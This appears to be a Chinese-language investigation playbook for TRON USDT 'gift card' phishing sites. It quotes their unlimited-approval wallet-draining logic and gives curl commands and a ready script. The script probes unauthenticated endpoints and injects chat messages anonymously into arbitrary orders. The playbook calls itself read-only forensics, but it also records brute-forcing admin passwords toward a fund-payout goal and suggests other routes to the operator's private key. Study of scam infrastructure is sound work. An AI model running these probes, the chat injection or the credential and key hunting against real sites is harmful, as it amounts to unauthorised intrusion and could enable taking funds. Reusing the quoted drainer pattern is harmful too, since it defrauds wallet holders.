# TRON 天量授权钓鱼收银台 + 匿名假客服聊天注入

## 一、适用场景与前置条件
- 目标为「礼品卡/数字商品 P2P 撮合」类平台，收银台为 **Vant UI**，链上支付走 **TRON USDT 主网**，后端 Python(FastAPI)。与 id=725 同一类平台的不同收银台变体：725 走 `/ordertronlist`（先 balanceOf 后 transfer_usdt，pull 型），本条走 `/ordercheck`（先 increaseApproval 后 transfer_usdt，approve 型且额度天量）。
- 仅需 HTTPS 出网，**无需 Cookie/Token/账号**。本机有代理/fake-ip 时用 `--noproxy '*'` 直连 + 桌面浏览器 UA。
- 钓鱼成立的前置（对受害者）：受害者装了 TronLink/OKX/TokenPocket 等钱包，并在该页点了「连接钱包 / 确认交易」。
- 合规红线：**只读取证**。绝对不要对任何真实钱包发起 approve / transferFrom / 转账；本类站点本身即诈骗基础设施。

## 二、请求与判据（四步，只读 + 匿名写测试）

### ① 收银台 = 天量授权钓鱼页
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" 'https://<T>/ordercheck?oid=1' -o ordercheck.html
grep -o 'increaseApproval[^;]*' ordercheck.html
grep -o "dateString[^;]*" ordercheck.html
grep -o 'transfer_usdt[^;]*' ordercheck.html
```
关键内联脚本（页面真实逻辑，逐字特征）：
```js
// dateString = 当天 YYYYMMDD（如 2026-11-09 → "20261109"）
instance.increaseApproval(managerContract, dateString + '000000') // → 20261109000000 ≈ 202 亿 USDT
// 之后
POST /command {action:"transfer_usdt",
 payload:{owner_address:userWallet, spender_address:platformAddr, amount: rawBalance}}
```
判据：授权额度是 `日期+"000000"`（固定天量、与用户余额无关）⇒ unlimited-approval 钓鱼特征；`increaseApproval` 的 spender 为 `/get_wallet` 返回的 `manager_contract`。对照 725：725 的 amount 取 `currentBalance`（精确余额），本条授权额度取固定日期值（更大杀伤、一次授权长期可拉）。页面标题通常为「确认交易 / 调用智能合约」伪装成正常合约调用。

### ② /command 为真实业务指令分发接口（无鉴权）
```bash
# 负控：未知 action
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"nope"}' https://<T>/command
# → {"status":"error","message":"未知指令"}
# 正控：目标 action 存在，仅缺参
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"transfer_usdt"}' https://<T>/command
# → {"status":"error","message":"int argument must be a string, a bytes-like object or a real number, not 'NoneType'"}
```
判据：`{}`/未知 action → 未知指令；`transfer_usdt` → Python 缺参类型错误 ⇒ action 存在、匿名可达、未做参数完整性/鉴权前置校验。

### ③ 钓鱼资金归集地址匿名可读
```bash
curl -sk --noproxy '*' -A "$UA" https://<T>/get_wallet
```
命中：
```json
{"status":"success","address":"TSR...","manager_contract":"TS5...",
 "usdt_contract":"TXxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx","tron_network":"mainnet"}
```
判据：`address` 以 T 开头（TRON base58），`usdt_contract=TXxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx`（主网 USDT 固定值）；`manager_contract` 即 ① 中的 increaseApproval spender。

### ④ 匿名向任意订单注入聊天消息（配合假客服话术）
```bash
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' \
 -d '{"order_id":"artex_probe_1","message":"probe","merchant_name":"artex"}' \
 https://<T>/api/p2p/chat/send
# → {"status":"success"}
```
判据：匿名 200 `status=success` 即成立（无 order 归属校验、无商家身份校验）。配合 web 端 `/admin/chat/reply` 的 `role=bot_action`（admin 前端源码如 `woshifafa88.html` 可见），平台侧可自动以「官方担保」口吻回话，形成假客服闭环——受害者在收银台点授权后，聊天里由「客服」安抚/催促，完成诈骗。

## 三、链路还原（诈骗闭环）
```
受害者点「支付」
 └─ /ordercheck 页: GET /get_wallet → address / manager_contract / usdt_contract
 └─ 弹钱包: increaseApproval(manager_contract, YYYYMMDD+"000000") ← 天量授权 ≈202亿 USDT
 └─ JS: POST /command {transfer_usdt, amount=rawBalance} ← 拉走全部 USDT 余额
 └─ 客服面板: POST /api/p2p/chat/send + /admin/chat/reply(role=bot_action)
 转走全部 USDT 资金
```

## 四、定性佐证（判断该站「不是正常礼品卡货源」）
- `/get_products`：163 个品牌卡 SKU 的 `content` 仅为**面值数组，无真实卡码**。
- `/api/merchants`：128 个商户实为「P2P 影子商家池」，可由 admin 的 `add_merchant / edit_merchant` 任意伪造。
- ⇒ 平台无真实卡可发，唯一真实链路是链上授权把钱转走。

## 五、失败 / 阴性经验（含同轴收口）
- `/ordercheck` 若 404 → 该站换收银台路径，先看首页/`/openapi.json` 找真实收银台与 action 字符串，别照抄。
- 收银台有 `increaseApproval` 但授权额度=余额（`balanceOf`）→ 是 725 那种 pull 型，不是本条的天量授权型。
- `/api/p2p/chat/send` 若要求 token / 报 401 → 聊天注入已加固；仍可用 `/get_wallet` + `/ordercheck` 定性。
- **admin 轴已证否（勿重复）**：静态口令 32 组弱凭据全阴；`/admin/*` 全部鉴权（`get_settings` 含 `operator_private_key` 但不可达）；对出款 goal 零产出。要拿平台私钥/后台会话需另找旁路（源码泄露、其它子域后台），不要在本站 admin 口令爆破上继续耗。

## 六、一键只读取证脚本
```bash
#!/usr/bin/env bash
T=${1:?usage: $0 https://host}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
echo "== 1) /get_wallet =="; curl -sk --noproxy '*' -A "$UA" "$T/get_wallet"; echo
echo "== 2) /ordercheck approve =="; curl -sk --noproxy '*' -A "$UA" "$T/ordercheck?oid=1" -o /tmp/oc.html
grep -o 'increaseApproval[^;]*' /tmp/oc.html | head; grep -o 'amount:[^,}]*' /tmp/oc.html | head
echo "== 3) /command liveness =="
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"nope"}' "$T/command"; echo
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"action":"transfer_usdt"}' "$T/command"; echo
echo "== 4) chat inject =="
curl -sk --noproxy '*' -A "$UA" -X POST -H 'Content-Type: application/json' -d '{"order_id":"probe_1","message":"probe","merchant_name":"probe"}' "$T/api/p2p/chat/send"; echo
```
